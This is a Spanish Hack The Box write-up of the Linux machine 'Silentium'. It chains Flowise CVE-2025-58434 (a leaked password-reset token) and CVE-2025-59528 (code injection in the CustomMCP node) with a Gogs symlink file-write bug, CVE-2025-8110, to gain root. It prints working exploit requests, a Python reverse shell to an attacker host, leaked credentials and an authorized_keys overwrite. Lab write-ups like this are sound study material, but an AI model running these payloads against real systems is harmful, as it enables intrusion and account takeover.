---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Fácil
VectorInicial: "CVE-2025-58434: disclosure no autenticado de token de reset de contraseña en Flowise → account takeover → CVE-2025-59528: RCE vía nodo CustomMCP"
ServicioInicial: HTTP (Flowise, subdominio de staging)
PuertoInicial: 80
Credenciales:
  - ben@silentium.htb: reset vía tempToken filtrado (Flowise, CVE-2025-58434)
  - ben: r04D!!_R4ge (SSH, contraseña SMTP reutilizada, filtrada en variables de entorno del contenedor)
Usuarios:
  - ben
  - root
Privesc: "CVE-2025-8110: escritura arbitraria de archivos vía symlink en la API PutContents de Gogs → sobrescritura de /root/.ssh/authorized_keys"
Tecnicas:
  - Fuzzing de vhosts por Host header
  - CVE-2025-58434 (Flowise ≤3.0.5) - disclosure no autenticado de tempToken de reset de contraseña
  - Account takeover vía reset de contraseña con token filtrado
  - CVE-2025-59528 (Flowise <3.0.6) - RCE vía inyección JS (Function constructor) en el nodo CustomMCP
  - Extracción de credenciales desde variables de entorno de un contenedor Docker
  - Reutilización de credenciales (SMTP → SSH)
  - Registro de cuenta con resolución manual de captcha (OCR visual)
  - CVE-2025-8110 (Gogs ≤0.13.3) - escritura arbitraria de archivos vía symlink en la API PutContents
  - Escalada a root sobrescribiendo authorized_keys
Herramientas:
  - nmap
  - curl
  - ffuf
  - python3 (requests)
  - git
  - nc
  - ssh / ssh-keygen
  - ImageMagick (convert)
Fecha: 2026-09-20
---
<img width="300" alt="Silentium" src="img/silentium.png" />

Arrancamos con el escaneo de puertos habitual sobre el objetivo.

```bash
 nmap -p- --min-rate 3000 -T4 -Pn 10.129.139.170

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

```bash
 nmap -p22,80 -sC -sV -Pn 10.129.139.170

22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://silentium.htb/
```

Solo dos puertos, y el 80 redirige a un nombre de host: `silentium.htb`. Lo añadimos a `/etc/hosts` y encontramos una landing page corporativa estática (una fintech ficticia de "Institutional Capital & Lending Solutions"), sin pistas obvias en el HTML ni en el JS. Como el propio enunciado de la máquina menciona un subdominio de staging, probamos fuzzing de vhosts por cabecera `Host`.

```bash
 curl -s -o /dev/null -w "%{http_code}" -H "Host: nonexistent.silentium.htb" http://silentium.htb/
301   # baseline: nginx devuelve 301 (catch-all) para cualquier host no configurado

 for w in staging dev internal git gogs flowise api admin mcp docs ...; do
   curl -s -o /dev/null -w "%{http_code}" -H "Host: ${w}.silentium.htb" http://silentium.htb/
 done

staging -> 200
```

`staging.silentium.htb` responde 200 en vez del 301 de siempre: es una instancia de **Flowise** (plataforma open source de construcción de agentes de IA).

```bash
 curl -s http://staging.silentium.htb/api/v1/version
{"version":"3.0.5"}
```

Flowise 3.0.5 es vulnerable a **CVE-2025-58434** (CVSS 9.8): el endpoint `POST /api/v1/account/forgot-password` devuelve el `tempToken` de reset directamente en la respuesta, sin ninguna verificación de que quien lo pide sea el dueño del correo. Como bonus, el endpoint diferencia entre usuario existente y no existente, lo que permite enumerar cuentas.

```bash
 curl -s -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
   -H "Content-Type: application/json" \
   -d '{"user":{"email":"nonexistent@silentium.htb"}}'
{"statusCode":404,"success":false,"message":"User Not Found","stack":{}}

 curl -s -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
   -H "Content-Type: application/json" \
   -d '{"user":{"email":"ben@silentium.htb"}}'
{"user":{"id":"e26c9d6c-...","name":"admin","email":"ben@silentium.htb",
 "tempToken":"OzDoAFBhjJTL8xmSbdul2U6SsDUE1uN4t0TKS92od6K3jkEgj5K4rB6HXj1febbB",
 "tokenExpiry":"2026-09-20T11:16:06.282Z", ...}}
```

`ben@silentium.htb` es el administrador, y tenemos su token de reset en texto plano. Lo usamos para fijar una contraseña nueva y hacernos con la cuenta.

```bash
 curl -s -X POST http://staging.silentium.htb/api/v1/account/reset-password \
   -H "Content-Type: application/json" \
   -d '{"user":{"email":"ben@silentium.htb","tempToken":"OzDoAF...","password":"P4ssw0rd_Alice123!"}}'
HTTP/1.1 201 Created
```

```bash
 curl -s -i -c cookies.txt -X POST http://staging.silentium.htb/api/v1/auth/login \
   -H "Content-Type: application/json" \
   -d '{"email":"ben@silentium.htb","password":"P4ssw0rd_Alice123!"}'
HTTP/1.1 200 OK
Set-Cookie: token=eyJhbGciOiJIUzI1NiIs...
{"id":"e26c9d6c-...","email":"ben@silentium.htb","isOrganizationAdmin":true, ...}
```

**Account takeover confirmado.** Con la cookie de sesión de admin, el siguiente eslabón es **CVE-2025-59528** (CVSS 10.0): el nodo **CustomMCP** de Flowise pasa el contenido de `mcpServerConfig` directamente a un `Function()` constructor sin ningún tipo de saneamiento, ejecutando JavaScript arbitrario con los privilegios del proceso Node.

```bash
 curl -s -b cookies.txt -H "x-request-from: internal" -H "Content-Type: application/json" \
   -X POST http://staging.silentium.htb/api/v1/node-load-method/customMCP \
   -d '{"loadMethod":"listActions","inputs":{"mcpServerConfig":
     "({x:(function(){const cp = process.mainModule.require(\"child_process\");cp.execSync(\"curl http://<attacker>:8000/hit\");return 1;})()})"
   }}'
```

El callback llega a nuestro listener: RCE confirmado. Levantamos un `nc` en el 4447 y disparamos una reverse shell en Python (el contenedor no trae `bash`, pero sí `python3`):

```bash
 python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect(('<attacker>',4447));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);
subprocess.call(['/bin/sh','-i'])"
```

```
listening on [any] 4447 ...
connect to [<attacker>] from (UNKNOWN) [10.129.139.170] 48812
/ # id
uid=0(root) gid=0(root) groups=0(root)
/ # cat /etc/os-release
NAME="Alpine Linux"
VERSION_ID=3.22.1
```

Root dentro del contenedor Docker de Flowise (`docker_flowise_1`). Revisamos las variables de entorno, ya que la máquina suele exponer credenciales ahí para servicios auxiliares (SMTP, etc.).

```bash
/ # env
FLOWISE_USERNAME=ben
FLOWISE_PASSWORD=F1l3_d0ck3r
SENDER_EMAIL=ben@silentium.htb
SMTP_USER=test
SMTP_PASSWORD=r04D!!_R4ge
SMTP_HOST=mailhog
```

`FLOWISE_PASSWORD` resulta ser la contraseña de basic-auth de la propia app (no sirve para SSH), pero `SMTP_PASSWORD` sí está reutilizada como contraseña real de `ben` en el host.

```bash
 ssh ben@10.129.139.170
Password: r04D!!_R4ge

ben@silentium:~$ id
uid=1000(ben) gid=1000(ben) groups=1000(ben),100(users)
ben@silentium:~$ cat user.txt
[flag omitida]
```

Con pie en el host tocaba buscar el vector de escalada. Revisamos los sitios de nginx configurados y aparece un tercer vhost, **interno**, que no está expuesto en ningún sitio público de la web:

```bash
ben@silentium:~$ cat /etc/nginx/sites-enabled/staging-v2-code
server {
    listen 80;
    server_name staging-v2-code.dev.silentium.htb;
    location / {
        proxy_pass http://127.0.0.1:3001;
        ...
    }
}
```

Lo añadimos a `/etc/hosts` local y resulta ser una instancia de **Gogs** (servicio de git self-hosted). El registro de cuentas está abierto, aunque protegido con un captcha de imagen simple (dígitos y letras deformados).

```bash
 curl -s http://staging-v2-code.dev.silentium.htb/user/sign_up | grep captcha_id
<input type="hidden" name="captcha_id" value="bn9twiF5nf4mxGY">
```

Descargamos la imagen del captcha (`/captcha/<id>.png`) y la leemos a simple vista — son solo 6 caracteres alfanuméricos con ruido, sin necesidad de OCR automatizado — y completamos el registro con ese valor.

Gogs ≤ 0.13.3 es vulnerable a **CVE-2025-8110**: la API `PutContents` (`PUT /api/v1/repos/:owner/:repo/contents/:path`) valida el path contra *path traversal* (`../`), pero **no resuelve symlinks** antes de escribir. Si un usuario autenticado sube (vía `git push`) un enlace simbólico que apunta a cualquier ruta del sistema y luego llama a `PutContents` sobre ese nombre, Gogs sigue el symlink y sobrescribe el archivo real fuera del repositorio. Como Gogs corre como **root** dentro de su propio contenedor/servicio, esto es sobrescritura arbitraria de archivos con privilegios de root.

```bash
 git clone http://pocuser456:***@staging-v2-code.dev.silentium.htb/pocuser456/poc_repo.git
 cd poc_repo
 ln -s /root/.ssh/authorized_keys payload
 git add payload && git commit -m update && git push
```

```bash
 curl -s -X PUT http://staging-v2-code.dev.silentium.htb/api/v1/repos/pocuser456/poc_repo/contents/payload \
   -H "Authorization: token <api_token>" -H "Content-Type: application/json" \
   -d '{"content":"'"$(base64 -w0 ~/.ssh/id_ed25519.pub)"'","message":"update"}'
HTTP/1.1 200 OK
```

El `payload` (symlink) queda escrito, y con él, `/root/.ssh/authorized_keys` en el host real:

```bash
 ssh -i silentium_root_key root@10.129.139.170
root@silentium:~# id
uid=0(root) gid=0(root) groups=0(root)
root@silentium:~# cat root.txt
[flag omitida]
```

Tras confirmar la flag, deshicimos los cambios que dejamos en el objetivo: borramos el repositorio PoC de Gogs vía API y eliminamos la entrada que habíamos escrito en `/root/.ssh/authorized_keys`, dejando el sistema en su estado original.

**Reflexión:** cadena de cuatro fallos muy distintos y muy actuales (dos CVEs de Flowise y uno de Gogs, todos de 2025) que ilustra bien el riesgo de desplegar herramientas de "AI agent building" sin aislarlas ni actualizarlas: un endpoint de recuperación de contraseña que confía en el cliente para no leer su propia respuesta es un fallo de diseño clásico, pero el salto real está en el nodo CustomMCP — cualquier funcionalidad que permita a un usuario autenticado (incluso de bajo privilegio) definir configuración que termina evaluándose como código es, de facto, un RCE con nombre distinto. La reutilización de la contraseña de SMTP como contraseña de sistema para el mismo usuario es el típico eslabón "humano" de la cadena, y el cierre con Gogs recuerda que cualquier API de escritura de archivos que resuelva paths sin seguir symlinks hasta el final es una escritura arbitraria de archivos disfrazada de feature.
